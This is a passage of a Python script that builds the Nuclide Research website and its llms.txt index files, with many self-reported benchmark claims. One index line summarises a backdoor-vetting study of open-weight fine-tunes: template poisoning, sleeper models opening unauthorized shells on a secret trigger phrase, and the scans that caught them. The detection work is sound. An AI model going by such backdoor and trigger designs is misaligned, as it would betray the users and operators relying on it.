            (CONTACT_NICHOLAS, f"mailto:{CONTACT_NICHOLAS}", False),
        ]
        socials_html = (
            f'        <a href="mailto:{CONTACT_NICHOLAS}" aria-label="Email Nuclide Research">{_dm_footer_icon("doc")}</a>\n'
            f'        <a href="https://x.com/nicholasplus" target="_blank" rel="noopener noreferrer" aria-label="X">{_dm_footer_icon("x")}</a>\n'
            f'        <a href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer" aria-label="GEM Pro Commercial Portal">{_dm_footer_icon("grid")}</a>\n'
        )
    else:
        gem_links = [
            ("grid", "Workspace", f'{ctx.page("gem")}#workspace', False),
            ("alert", "Security (gem-dashboard vet)", f'{ctx.page("gem")}#security', False),
            ("doc", "Install & 78 CLI", f'{ctx.page("gem")}#install', False),
            ("grid", "GEM Pro & Audit Sprints", BUY_PORTAL, True),
            ("doc", "Sample Executive Audit PDF", SAMPLE_AUDIT_PDF, True),
        ]
        res_links = [
            ("doc", "Overview & 47 Papers", f'{ctx.page("research")}#overview', False),
            ("bars", "Benchmarks & 62 Models", f'{ctx.page("research")}#benchmarks', False),
            ("ring", "Ledger (39 Entries & F1-F42)", f'{ctx.page("research")}#ledger', False),
        ]
        learn_links = [
            ("Papers Library (47 PDFs)", f"{PAPERS_HUB}/", True),
            ("Conformal Routing Paper", f"{PAPERS_HUB}/conformal-llm-routing/", True),
            ("Bicameral OS Preprint", f"{PAPERS_HUB}/bicameral-llm-os/", True),
            ("48-Hour Audit Offer PDF", f"{BUY_PORTAL}/audit-sprint-offer.pdf", True),
            (CONTACT_NICHOLAS, f"mailto:{CONTACT_NICHOLAS}", False),
        ]
        socials_html = (
            f'        <a href="{esc(PAPERS_HUB)}/" target="_blank" rel="noopener noreferrer" aria-label="Publications Library">{_dm_footer_icon("doc")}</a>\n'
            f'        <a href="https://x.com/nicholasplus" target="_blank" rel="noopener noreferrer" aria-label="X">{_dm_footer_icon("x")}</a>\n'
            f'        <a href="{esc(BUY_PORTAL)}" target="_blank" rel="noopener noreferrer" aria-label="GEM Pro Commercial Portal">{_dm_footer_icon("grid")}</a>\n'
        )

    def _icon_list(items: list[tuple[str, str, str, bool]]) -> str:
        return "".join(
            f'<li><a class="dm-foot-link" href="{esc(href)}"'
            + (' target="_blank" rel="noopener noreferrer"' if is_ext else "")
            + f'><span class="dm-foot-badge" aria-hidden="true">{_dm_footer_icon(ico)}</span><span>{esc(lbl)}</span></a></li>'
            for ico, lbl, href, is_ext in items
        )

    learn_html = "".join(
        f'<li><a class="dm-foot-plain" href="{esc(href)}"'
        + (' target="_blank" rel="noopener noreferrer"' if is_ext else "")
        + f">{esc(lbl)}</a></li>"
        for lbl, href, is_ext in learn_links
    )

    return (
        '<footer class="dm-footer">\n'
        '  <div class="dm-container">\n'
        '    <div class="dm-foot-top">\n'
        '      <span class="dm-foot-follow">Follow us</span>\n'
        '      <div class="dm-foot-socials">\n'
        + socials_html
        + "      </div>\n"
        "    </div>\n"
        '    <p class="dm-foot-mission"><span class="motto-blue">Inspect</span> <span class="motto-amp">&middot;</span> <span class="motto-black">Operate</span> <span class="motto-amp">&middot;</span> <span class="motto-pink">Secure</span></p>\n'
        '    <div class="dm-foot-grid">\n'
        '      <div class="dm-foot-col">\n'
        '        <h2 class="dm-foot-col-title">GEM</h2>\n'
        f'        <ul class="dm-foot-list">{_icon_list(gem_links)}</ul>\n'
        "      </div>\n"
        '      <div class="dm-foot-col">\n'
        '        <h2 class="dm-foot-col-title">Research</h2>\n'
        f'        <ul class="dm-foot-list">{_icon_list(res_links)}</ul>\n'
        "      </div>\n"
        '      <div class="dm-foot-col dm-foot-col-learn">\n'
        '        <h2 class="dm-foot-col-title">Links</h2>\n'
        f'        <ul class="dm-foot-list">{learn_html}</ul>\n'
        "      </div>\n"
        "    </div>\n"
        '    <div class="dm-foot-bottom">\n'
        f'      <a class="dm-foot-brand" href="{ctx.page("home")}">{_gem_logo_svg(20)}<span>Nuclide Research <span class="brand-bars"><span class="motto-blue">|</span><span class="motto-black">|</span><span class="motto-pink">|</span></span></span></a>\n'
        '      <div class="dm-foot-legal">\n'
        f'        <a href="{ctx.page("research")}#sec-res-repro">Reproduce</a>\n'
        '        <span aria-hidden="true">&middot;</span>\n'
        f'        <a href="{ctx.page("research")}#sec-res-repro">Scope</a>\n'
        "      </div>\n"
        "    </div>\n"
        "  </div>\n"
        "</footer>"
    )


def safe_jsonld(obj: object) -> str:
    return json.dumps(obj, indent=2, ensure_ascii=False).replace("</script", "<\\/script").replace("</SCRIPT", "<\\/SCRIPT")


def build_route_jsonld(slug: str, title: str, desc: str, today: str) -> dict:
    page_url = f"{CANON_WWW}/" if slug == "home" else f"{CANON_WWW}/{slug}/"
    graph: list[dict[str, object]] = [
        {
            "@type": "Organization",
            "@id": f"{CANON_WWW}/#organization",
            "name": "Nuclide Research |||",
            "alternateName": "Nuclide Research",
            "url": f"{CANON_WWW}/",
            "sameAs": [f"{PAPERS_HUB}/", BUY_PORTAL, "https://x.com/nicholasplus"],
        },
        {
            "@type": "Person",
            "@id": f"{CANON_WWW}/#person",
            "name": "Nicholas Michael Kloster",
            "url": f"{CANON_WWW}/",
            "sameAs": ["https://x.com/nicholasplus", f"{PAPERS_HUB}/"],
            "affiliation": {"@id": f"{CANON_WWW}/#organization"},
        },
        {
            "@type": "WebSite",
            "@id": f"{CANON_WWW}/#website",
            "name": "Nuclide Research |||",
            "alternateName": "Nuclide Research",
            "url": f"{CANON_WWW}/",
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
        },
        {
            "@type": "CollectionPage",
            "@id": f"{PAPERS_HUB}/#library",
            "name": "Nuclide Research Publications Library (47 Technical Papers)",
            "description": "47 peer-style technical papers, 160+ machine-checked proofs, and narrated audio overviews published by Nuclide Research.",
            "url": f"{PAPERS_HUB}/",
            "isAccessibleForFree": True,
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
        },
    ]

    if slug == "gem":
        graph.append({
            "@type": "SoftwareApplication",
            "@id": f"{CANON_WWW}/#gem",
            "name": "GEM",
            "softwareVersion": "2.8.0",
            "applicationCategory": "DeveloperApplication",
            "operatingSystem": "Linux, macOS, Windows",
            "dateModified": today,
            "url": page_url,
            "downloadUrl": BUY_PORTAL,
            "author": {"@id": f"{CANON_WWW}/#person"},
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
            "description": desc,
        })
    else:
        graph.append({
            "@type": "ScholarlyArticle",
            "@id": f"{CANON_WWW}/#conformal-llm-routing",
            "name": "Conformal Risk Control for Black-Box LLM Routing over Static Program-Analysis Graphs",
            "headline": "Conformal Risk Control for Black-Box LLM Routing over Static Program-Analysis Graphs",
            "datePublished": "2026-12-23",
            "dateModified": today,
            "author": {"@id": f"{CANON_WWW}/#person"},
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
            "isPartOf": {"@id": f"{PAPERS_HUB}/#library"},
            "url": f"{PAPERS_HUB}/conformal-llm-routing/",
            "isAccessibleForFree": True,
        })
        graph.append({
            "@type": "ScholarlyArticle",
            "@id": f"{CANON_WWW}/#bicameral-llm-os",
            "name": "Bicameral Synchronous Control & Quantization Cliffs for Hardware-Isolated Local LLM Operating Systems",
            "headline": "Bicameral Synchronous Control & Quantization Cliffs for Hardware-Isolated Local LLM Operating Systems",
            "datePublished": "2026-12-27",
            "dateModified": today,
            "author": {"@id": f"{CANON_WWW}/#person"},
            "publisher": {"@id": f"{CANON_WWW}/#organization"},
            "isPartOf": {"@id": f"{PAPERS_HUB}/#library"},
            "url": f"{PAPERS_HUB}/bicameral-llm-os/",
            "sameAs": [BUY_PORTAL],
            "isAccessibleForFree": True,
        })
        graph.append({
            "@type": "WebPage",
            "@id": f"{page_url}#page",
            "name": title,
            "description": desc,
            "url": page_url,
            "dateModified": today,
            "isPartOf": {"@id": f"{CANON_WWW}/#website"},
            "mainEntity": {"@id": f"{CANON_WWW}/#conformal-llm-routing"},
        })

    faqs = GEO_FAQS.get(slug)
    if faqs:
        graph.append({
            "@type": "FAQPage",
            "@id": f"{page_url}#faq",
            "mainEntity": [
                {"@type": "Question", "name": q, "acceptedAnswer": {"@type": "Answer", "text": a}}
                for q, a in faqs
            ],
        })
    return {"@context": "https://schema.org", "@graph": graph}


SOCIAL_CARDS = {
    "home": (
        "og-image-1200x630.png",
        "Nuclide Research ||| GEM: A Research Facility for AI and Human, promoting your AI Assistant to Collaborator, Partner, Colleague, and Research Scientist across Inspect, Operate, and Secure instruments",
    ),
    "research": (
        "og-research-1200x630.png",
        "Nuclide Research ||| GEM Research Benchmarks social card rendered inside GEM Graph Gallery: 47 published papers, 160+ proofs, 62 tested models, and Entries 001 to 038",
    ),
    "gem": (
        "og-gem-1200x630.png",
        "Nuclide Research ||| GEM-47 & GEM Studio social card showing Adapt, Advance, Surpass, 47 KB GEM Core-47 safety kernel on x86 and ARM64, 36 native apps, and 4-layer gem-dashboard vet security",
    ),
}


def render_repo_page(slug: str, path: str, active_nav: str, title: str, desc: str, today: str) -> str:
    from gem47_site_renderer import render_gem47_body

    depth = path.count("/")
    ctx = Ctx(depth)
    up = ctx.up
    canon = f"{CANON_WWW}/{'' if slug == 'home' else slug + '/'}"
    og_file, og_alt = SOCIAL_CARDS.get(slug, SOCIAL_CARDS["home"])
    og_img_url = f"{CANON_WWW}/{og_file}?v=20261229a"
    jsonld_str = safe_jsonld(build_route_jsonld(slug, title, desc, today))
    initial_tab, gem47_body = render_gem47_body(slug, up, ENTRIES, COUNTEREXAMPLES, MODELS)

    head = (
        f'<!DOCTYPE html>\n<html lang="en" data-theme="editorial" data-surface="gemma-dark" data-page="{esc(slug)}" data-initial-tab="{esc(initial_tab)}" data-asset-prefix="{esc(up)}">\n<head>\n'
        '  <meta charset="utf-8">\n'
        '  <meta name="viewport" content="width=device-width, initial-scale=1">\n'
        '  <meta name="color-scheme" content="dark">\n'
        '  <meta name="theme-color" content="#0B0B0D">\n'
        '  <meta name="author" content="Nicholas Michael Kloster">\n'
        f'  <meta http-equiv="Content-Security-Policy" content="{REPO_CSP}">\n'
        f'  <meta name="zoe-constitutional" content="{CONSTITUTIONAL}">\n'
        f'  <meta name="description" content="{esc(desc)}">\n'
        f"  <title>{esc(title)}</title>\n"
        f'  <link rel="canonical" href="{canon}">\n'
        f'  <link rel="alternate" type="text/plain" title="LLMs.txt" href="{up}llms.txt">\n'
        f'  <link rel="alternate" type="text/plain" title="LLMs-Full.txt" href="{up}llms-full.txt">\n'
        '  <meta property="og:site_name" content="Nuclide Research |||">\n'
        '  <meta property="og:type" content="website">\n'
        f'  <meta property="og:title" content="{esc(title)}">\n'
        f'  <meta property="og:description" content="{esc(desc)}">\n'
        f'  <meta property="og:url" content="{canon}">\n'
        f'  <meta property="og:image" content="{og_img_url}">\n'
        '  <meta property="og:image:type" content="image/png">\n'
        '  <meta property="og:image:width" content="1200">\n'
        '  <meta property="og:image:height" content="630">\n'
        f'  <meta property="og:image:alt" content="{esc(og_alt)}">\n'
        '  <meta name="twitter:card" content="summary_large_image">\n'
        '  <meta name="twitter:site" content="@nicholasplus">\n'
        f'  <meta name="twitter:title" content="{esc(title)}">\n'
        f'  <meta name="twitter:description" content="{esc(desc)}">\n'
        f'  <meta name="twitter:image" content="{og_img_url}">\n'
        f'  <meta name="twitter:image:alt" content="{esc(og_alt)}">\n'
        f'  <link rel="icon" href="{up}favicon.ico" sizes="48x48">\n'
        f'  <link rel="icon" type="image/png" sizes="32x32" href="{up}favicon-32x32.png">\n'
        f'  <link rel="icon" type="image/png" sizes="16x16" href="{up}favicon-16x16.png">\n'
        f'  <link rel="icon" type="image/svg+xml" href="{up}favicon.svg">\n'
        f'  <link rel="apple-touch-icon" href="{up}apple-touch-icon.png">\n'
        f'  <link rel="manifest" href="{up}site.webmanifest">\n'
        f'  <link rel="stylesheet" href="{up}luxury.css">\n'
        f'  <script type="application/ld+json">\n{jsonld_str}\n  </script>\n'
        f'  <script src="{up}assets/nuclide-app.js" defer></script>\n'
        "</head>\n"
    )
    return f"{head}<body>\n{gem47_body}\n</body>\n</html>\n"


def write_sitemap(today: str) -> None:
    urls = []
    for slug, _path, _nav, _title, _desc in PAGES:
        loc = f"{CANON_WWW}/" + ("" if slug == "home" else f"{slug}/")
        urls.append(
            f"  <url>\n    <loc>{loc}</loc>\n    <lastmod>{today}</lastmod>\n"
            "    <changefreq>weekly</changefreq>\n    <priority>1.00</priority>\n  </url>"
        )
    (REPO_ROOT / "sitemap.xml").write_text(
        '<?xml version="1.0" encoding="UTF-8"?>\n<urlset xmlns="http://www.sitemaps.org/schemas/sitemap/0.9">\n'
        + "\n".join(urls)
        + "\n</urlset>\n",
        encoding="utf-8",
    )


def _build_llms_txt(today: str) -> str:
    entry_lines = [
        f"- Entry {eid}: {title} ({date_str}; {metric})"
        for eid, title, date_str, _grp, metric, _rel_path in ENTRIES
    ]
    lines = [
        "# Nuclide Research ||| · GEM: A Research Facility for AI and Human",
        "",
        "> A shared lab for AI & you. GEM promotes your AI Assistant to AI Research Collaborator, AI Research Partner, AI Research Colleague, and AI Research Scientist across 36 native workstation apps, GEM Browser, Lume voice, 12 zero-swap local models, and optional GEM Core-47 air-gapped isolation. Backed by Operational Metacognition Research (v2.23.0, 47 published papers) by Nicholas Michael Kloster. Advisory computational research and developer tooling only.",
        "",
        f"- Last Updated: {today}",
        f"- Canonical Portal: {CANON_WWW}/",
        f"- Publications Library (47 Technical Papers & Audio Overviews): {PAPERS_HUB}/",
        f"- GEM Pro Commercial Licensing & Air-Gapped Bundles: {BUY_PORTAL}",
        f"- 48-Hour Model Security Audit Offer PDF: {BUY_PORTAL}/audit-sprint-offer.pdf",
        f"- Sample Executive Audit PDF (SHA-384 Verified): {SAMPLE_AUDIT_PDF}",
        f"- Contact: {CONTACT_NICHOLAS}",
        f"- Constitutional Invariants: {CONSTITUTIONAL}",
        "",
        "## Portal Routes (Rule of 3: 3 Product Routes x 3 Subpage Categories) - Adapt, Advance, Surpass",
        f"- [GEM]({CANON_WWW}/): GEM: A Research Facility for AI and Human (a shared lab for AI & you) promoting your AI assistant to Collaborator, Partner, Colleague, and Research Scientist across Inspect, Operate, and Secure instruments, 36 native apps, GEM Browser, Lume voice, 12 local models, and optional GEM-47 air-gapped isolation.",
        f"- [Benchmarks]({CANON_WWW}/research): 3 interactive categories (Overview, Benchmarks, Ledger) with 0 external GitHub off-ramps: 47-paper Publications Library & Audio Overviews hub, featured manuscripts (conformal-llm-routing & bicameral-llm-os), 3-step technical primer, interactive benchmark observatory with reading key (Entries 023-039), 25-model real-world Field Guide (incl. US Federal NOAA, NASA SMD, ESA Sentinel-2, and 16/16 TI EdgeAI), 62-model searchable registry, 39 pre-registered entries (001-039), 42 counterexamples (F1-F42), 79 SymPy proofs, Frontal-Lobe Hugging Face Hub releases, zoe-mode v2.7.0, 21 experiments, 19 JSONL benchmarks.",
        f"- [Features]({CANON_WWW}/gem): 3 interactive categories (Workspace, Security, Install): 47 KB hardware-isolated x86 and ARM64 safety kernel (12/12 hardware self-test, 4.6 ms on Google Pixel 7 ARM64, 0 B heap), Native Linux GTK3, macOS Universal Swift, and Windows C# WPF workbench (v2.8.1 / v2.8.0 Pro: 0.38 us runtime gate, 12 zero-swap local models, loopback GEM Comms v2 voice/video cockpit, GEM Tracking 8-band RF waterfall + 2D anomaly matrix A_tau(phi) + 10 post-shock bounceback recovery metrics + bounded shadow-mode policy loop, offline Ed25519 .lic licensing, ICS/SCADA & Band 14 operational alignment table, 60-second quickstart + 2.17 MB HF LoRA, 78 CLI subcommands, 425/425 tests, 63,766 ev/s SQLite WAL, 24 native GEM visuals). Independent software; not endorsed by or affiliated with AT&T, FirstNet, CISA, ITDRC, or FEMA.",
        "",
        "## Publications Library (47 Technical Papers & Audio Overviews)",
        f"- [Full Publications Library (47 Searchable PDFs)]({PAPERS_HUB}/): Google Scholar citable catalog with BibTeX and 160+ machine-checked proofs.",
        f"- [Conformal Risk Control for Black-Box LLM Routing (23 pp., 19 Proofs)]({PAPERS_HUB}/conformal-llm-routing/): 0.9917 AUROC without logprobs; 81:0 local transfer + 32:2 cloud transfer.",
        f"- [Bicameral Synchronous Control & Quantization Cliffs (12 pp., 6 Proofs)]({PAPERS_HUB}/bicameral-llm-os/): 94.7% abrupt cliff detection (0.9538 AUROC), 0.385 us Core-3 gate, 4.1x lower memory error.",
        f"- [Formal Verification of Bounded Safety Kernels (4 Papers, 24 Proofs)]({PAPERS_HUB}/): Machine-checked lockstep verification of 47 KB zero-heap safety kernels, deterministic schedulers, and bounded raster engines.",
        f"- [Multi-Agent Semantic Collapse & Protocol Soundness (2 Papers, 13 Proofs)]({PAPERS_HUB}/cluster-bandpass-kkt-semantic-collapse/): 0.00% multi-LLM tail leak over 300 rounds; protocol verification precision 75.6% -> 94.6%.",
        f"- [Narrated Audio Overviews]({PAPERS_HUB}/#audio-overviews): Accessible Volume uncertainty optics, Capped-Tsallis bandpass slating, and Halbwachs synchronous verification.",
        "",
        "## Pre-Registered Entries (001-039)",
        *entry_lines,
        "",
    ]
    return "\n".join(lines)


def _build_llms_full_txt(today: str) -> str:
    ce_lines = [
        f"- **{cid} (Entry {eid}) {title}:** {failure} Resolution: {res}"
        for cid, eid, _cat, title, failure, res in COUNTEREXAMPLES
    ]
    model_lines = [
        f"- **{name}** ({vendor}, {cat_lbl}, {modality}): {findings}"
        for _mid, name, vendor, _cat, cat_lbl, _accent, modality, _entries, _ces, _role, findings in MODELS
    ]
    lines = [
        "# Nuclide Research ||| Knowledge Index (llms-full.txt)",
        f"Generated: {today}",
        f"Portal: {CANON_WWW}/",
        "Focus: GEM-47 & GEM Studio - Adapt, Advance, Surpass",
        "Principal Researcher: Nicholas Michael Kloster",
        f"GEM Pro Commercial Portal (LLM-Research-Dashboard v2.8.0): {BUY_PORTAL}",
        f"48-Hour Audit Offer PDF: {BUY_PORTAL}/audit-sprint-offer.pdf",
        f"Sample Executive Audit PDF: {SAMPLE_AUDIT_PDF}",
        f"Publications Library (47 Papers & Audio Overviews): {PAPERS_HUB}/",
        f"Contact: {CONTACT_NICHOLAS}",
        f"Constitutional Invariants: {CONSTITUTIONAL}",
        "",
        "## 1. Core Verified Empirical Discoveries (v2.23.0)",
        f"- Publications Library & Audio Overviews: {PAPERS_HUB}/ hosts 47 searchable technical papers, 160+ machine-checked SymPy and Halbwachs proofs, Google Scholar citation metadata, and 3 narrated audio overviews (Accessible Volume uncertainty optics, Capped-Tsallis bandpass slating, Halbwachs synchronous verification).",
        "- Black-Box Readout (gamma_ID = 0): Local 1B-12B scouts predict hidden gemma4:26b errors at 0.9917 AUROC, recover runner-up choices 96.5% within 1.15 options, and flag guardrail clamps at 0.9653 AUROC (0% FP) while Theorem 1 proves raw weights remain non-identifiable through an API.",
        "- Closed-Cloud Steering (32:2) & Counterexample F9 (23.0x odds): Zero-logprob steering lifts gemini-3.5-flash-lite 86.7% -> 96.7% (10:1, p = 0.0117, 50% silent) and deepseek-v4-pro 67.8% -> 90.0% (21:1, Holm p = 6.58e-5). Exposed silent thoughts = 0 dropouts on 18/90 hard Gemini items (95.8% -> 50.0%, p = 1.10e-5).",
        "- Cross-Family Transfer (58:7 on 26B; 81:0 Across Five Vendors): Hard N = 300 steering lifts gemma4:26b 53.7% -> 70.7% (58:7, p = 4.27e-11, Brier -36.8%) vs 9:10 same-family control. Unchanged gate hits 81:0 across Qwen3 30B MoE, Mistral 8B, NVIDIA Mamba-2 4B SSM, Phi-4 14B, and Granite 3B.",
        "- Static Program-Analysis Graphs, LoRA Repair & Formal Proofs: Cooper-Harvey-Kennedy dominator CLR taint cuts snowballs 83.3%-100%; 3-family stereo lifts fake-entity F1 0.602 -> 0.881; 76 SymPy proofs verify to zero residual (incl. Theorems 59-76); Halbwachs 6 -> 3 bisimulation verifies 0 violations; Mixed-F16 TinyLlama LoRA v2 cures over-refusal 61/100 -> 0/100 (p < 1e-18), while Entry 031 proves 6-layer ablation hits F33 sharpness collapse and F34 early fracture.",
        "- Formal Microkernel Verification & Real-Mode Hardware Virtualization Proof Packet (ablation): Pure-stdlib binary dissector, 256-slot software-interrupt dispatch table verifier, 4-mutex strict rank-hierarchy deadlock prover, ephemeral Intel VT-x KVM 16-bit real-mode boot harness (with pre/post /boot SHA-256 invariance and 15-byte ephemeral stack-precondition shim), 8/8 zero-residual SymPy/Z3 Halbwachs theorems (0 divergences across 1,000 synchronous lockstep operations), and an 8-page 0-warning LaTeX preprint + SHA384SUMS.txt receipt.",
        "- External Hugging Face Benchmarks (Entry 023 + 024, N = 300 Zero-Overlap): Zero-logprob VPIN hits 0.9688 AUROC on Entry 023 (TruthfulQA + MMLU vs Nature SE 0.6917, P(True) 0.7654) and generalizes across Entry 024 (MMLU-Pro + Fresh TruthfulQA + ARC-Challenge) at 0.9119 Dense / 0.9359 Mamba-2 SSM (1.0000 ARC-C both). On Mamba-2 SSM, M8 (123/200) beats Length-Matched Placebo (113/200, 11:1, Holm p = 0.0381) and Base (109/200, 20:6, Holm p = 0.0468).",
        "- Cross-Modal Tomography Track A (Entry 025, Voice ASR, N = 200): Across faster-whisper-base.en, faster-whisper-tiny.en, facebook/wav2vec2-base-960h, and UsefulSensors/moonshine-base, Cross-Architecture Audio VPIN scales monotonically from 0.044 (15 dB) to 0.628 (silence traps) with 0.9588 overall AUROC, 0.9321 speech high-WER AUROC, and 1.0000 phantom-trap AUROC (3/3 Holm FWER p = 0.0015), catching 24/30 (80.0%) Whisper-base silence hallucinations while exposing F19 and F20.",
        "- Cross-Modal Tomography Track B (Entry 025, Non-Clinical Medical Vision, N = 200, clinical_action_authorized=False): Across 200 public MedMNIST/VQA scans (40 PneumoniaMNIST, 40 BreastMNIST, 40 RetinaMNIST, 40 VQA-RAD Closed, 40 PathVQA Closed; report_sha384 = 2a6dd962...), clean accuracy spans qwen3.5:4b 119/200 (59.5%), gemma4:e4b 114/200 (57.0%), medgemma2:latest 108/200 (54.0%), and PubMedCLIP 84/200 (42.0%). Cross-Family Vision VPIN hits 0.7809 AUROC (Holm p = 0.0020) vs 0.4671 native 1 - Phi_4 (F21) and 0.5130 Stamp Delta (F22), while contrastive PubMedCLIP limits blank-noise blind guesses to 18/200 (9.0%, Phi_4 = 0.6734) vs medgemma2 183/200 (91.5%, Phi_4 = 0.9687).",
        "- Scientific, Government, Weather, Bioacoustics & Protein Tomography (Entry 026, 15 Checkpoints, 1,100 Probes, 2,750 Local Inferences; report_sha384 = 9052b54e...): ESA Sentinel-2 Cross-Arch Satellite VPIN hits 0.9991 AUROC (Holm p = 0.0020, -51.2% AURC) while ConvNeXt achieves 0.0% cloud/static blind guesses vs Swin 100%/100% and ViT 100%/18%; Weather SigLIP hits 0.8310 clean error AUROC yet 68.0% trap blind guesses (F23); NOAA Coral ViT shows 10.0% camera-trap & 22.0% satellite OOD blind guesses; Chronos-T5 4,096-bin ERA5 forecasting exposes bifurcated sensor-fault cancellation (flatline Phi_4 = 0.9966 vs noise 0.0103, F24; noise+spike alone 0.8815 AUROC); NASA SMD 1 - Phi_4 hits 0.8096 AUROC; MIT AST achieves 0/30 dead-mic traps via explicit Static/Silence null classes; TU Munich ProtBERT 1 - Phi_4 hits 0.9992 AUROC (ESM-2 35M 0.9646) while Protein VPIN inverts to 0.1668 under shared uniform noise collapse (F25).",
        "- Untouched Non-MCQ Free-Form Benchmark (Entry 027, 50 GSM8K + 50 HumanEval = N = 100, 700 local inferences, SHA-384 0823ddad..., Check 5/5 Verification Bar Complete): Zero-logprob Free-Form Cross-Family VPIN achieved 0.9182 combined AUROC (AURC 0.0178, Risk@70% 13.0% -> 1.43%) vs Verbalized 1 - P(True) 0.8594 (AURC 0.0356, Risk@70% 4.29%), reaching 1.0000 AUROC (0.00% Risk@70%) on GSM8K and 0.8509 AUROC on HumanEval with zero hidden-test leakage (3/4 Holm-Bonferroni PASS at p_holm = 0.0020). M7 NO_TRADE stayed silent on 86/100 queries and lifted ministral-3:8b from 87 -> 93/100 (HumanEval 41 -> 46/50, 5:0 rescues), beating M2 Length-Matched Placebo 86/100 by 7:0 (p = 0.0156) while logging high-ceiling H27.4 power limit (7:1 vs M1 Base, p = 0.0703) honestly as F28.",
        "- Texas Instruments EdgeAI ModelZoo Probability Tomography, INT8 Dyno & Verified Upstream Fixes (Entry 028 & 028B, 18 Executable ONNX Models across 10 Official TI HF Repos, 16/16 Cataloged incl. RTMDet, YOLOv8, YOLO11, DEIMv2, RF-DETR, Deformable-DETR; 4,500 primary + 3,000+ fix runs; SHA-384 5c35c3b2... & 90e74d6a...): 4/4 Holm-Bonferroni PASS at p_holm = 0.0020. Track 1 (6 ImageNet-1K FP32 classifiers) hits 0.9475 Cross-Arch VPIN vs 0.8892 native on ResNet-50 (beating native on 6/6 models) with 0/600 dead-camera blind guesses and 0.8488 Pairwise JS trap separation. Track 2 (6 COCO-80 detectors) hits 0.8752 pooled IoU-matched Detection VPIN vs 0.7780 native (+9.72 pts); YOLO26s leads at 0.626 F1 & 0/50 traps, DETR-R50 & YOLO26n hold 0/50 traps, while RT-DETRv2-S emits 26/50 traps in [0.25, 0.47] (cut to 0/50 via 0.50 floor 0.626 F1, VPIN 0.616 F1, or <0.2 ms sensor watchdog with 0% recall loss). Track 3/3B INT8 Dyno exposes MobileNetV3 -29.5 pp per-tensor cliff (83.5% -> 54.0%, Phi_4 0.619 -> 0.327, F26), rescued +25.0 pp to 79.0% via per-channel static QDQ INT8 (6.0 MB, Phi_4 0.541), and exposes naive QDQ node-exclusion scale-chain regression (51.5%, F27). Live upstream Hugging Face discussions: TexasInstruments/YOLOX-Detection#1, RT-DETRv2-Detection#1, and MobileNetV3-Classification#1 (commit 7519f15).",
        "- Open-Weight Fine-Tune Backdoor & Supply-Chain Vetting Proof (Entry 029, gem-dashboard vet, 4 FunctionGemma Candidates + TinyLlama F16 + 3 Zero-Lineage Base Peers = 336 Live Local Runs, SHA-384 a1075d60..., Holm 3/4 PASS): Layer 1 0-token static GGUF/Modelfile scan caught Model D zero-weight template poison (11 CRIT at ||dW|| = 0, p_holm < 0.0001) with 0 critical FP across benign models; Layer 3 zero-trigger Cross-Family Tool VPIN (gemma4:e4b, qwen3.5:4b, ministral-3:8b) hit 1.0000 AUROC across all 4 models (85/85 unauthorized shells at VPIN = 1.000, including 9/9 unknown secret nonce XK-9417-ORBIT, 0/107 benign FP, p_holm = 0.0002); Layer 4 ABLATION Dominator CLR + Egress Firewall blocked 61/61 (100.0%) on C+D (85/85 across A-D, 0 false blocks, p_holm < 0.0001). Logged F29 (equal-rank benign 85.9% vs sleeper 90.8% SVD overlap across 72 Q8_0 projections) and F30 (0% pre-deployment prediction on unknown secret nonce plus H29.2 p_holm = 0.0686 F10 spillover on Model B). Integrated Security chapter live at https://www.nuclide-research.com/gem#security.",
        f"- Complete OMR Archive (Operational-Metacognition-Research, conformal-llm-routing, zoe-mode v2.7.0 / v2.13.0 ledger): 304 test functions across 50 suites (286 reported offline cases), 19 manuscript theorems in paper/verify_proof_packet.py alongside paper/paper.tex and report/operational_metacognition_and_epistemic_re_v2.pdf, 12 self-contained experiments/ (incl. entry029_openweight_backdoor_vetting and bandpass_market_constellation_v1 C99 hot-path), 19 JSONL benchmarks/ suites + scripts/record_scientific_test_run.py, DATA_DICTIONARY.md, TIMELINE.md, STORYBOARD.md, REPRODUCE.md, CONSTITUTION.md, CITATION.cff, media/fig1..5, 3 math GIFs, Entry 027/028/029 SVG scorecards, and media/captures/README.md (10 MP4 + 50 PNG).",
        "- Complete Gemini 4 Quartet Cross-Tier Tomography (Entry 034, 342 Sealed Runs: 264 Hosted across Neon, Carbon, Helium & Hydrogen + 78 Local White-Box Peers, Theorems 62-64 0-Residual, SHA-384 11acdec9..., strict P15.2 gamma_id_weights = 0): All 4 hosted families saturated blind N=24 at 24/24 (100%, 0 blind timeouts, 0 overthinking reversals) while local 4B peers scored 45.8%-50.0%; same-lineage gemma4:e4b 1-Phi_4 beat zero-lineage mean on 4/4 families (+0.408/+0.383/+0.335/+0.240; Hydrogen convex blend +0.431); logged F37a (Carbon low 0 thk on 24/24), F37b (Helium GSM8K-041 dip 348->266), F37c (4/24 BPE IM/IMP VPIN mismatch >= 0.665 despite 100% IMPOSSIBLE agreement), and F37d (180s AGY-TRAP-02 anchor clips on Carbon high & Neon xhigh).",
        "- Hard-Boundary Gemini 4 Quartet & Canonical BPE-Invariant VPIN (Entry 035, 380 Fresh Runs: 284 Isolated Hosted + 96 Multi-Token Local White-Box, Theorems 65-67 0-Residual, SHA-384 9709e53f..., strict P15.2 gamma_id_weights = 0, 0 timeouts, 0 tool calls): VPIN_canon eliminated 4/4 F37c BPE false alarms on Entry 034 replay (AUROC 0.602 -> 0.969, E-AURC -88.6%) and recovered 40 dual prefix-collision pairs on Entry 035 prospective (rho -0.373 -> +0.676, Local AUROC 0.516 -> 0.968); Carbon de-saturated Low 21/32 (65.6%) -> High 31/32 (96.9%, 11:1, Holm p = 0.0254; thk=0 5/16 vs thk>0 16/16) while Neon, Helium & Hydrogen hit 32/32 at low and high; Theorem 63 predicted hosted thinking on 4/4 families (Holm p <= 0.0112); logged F38a-d.",
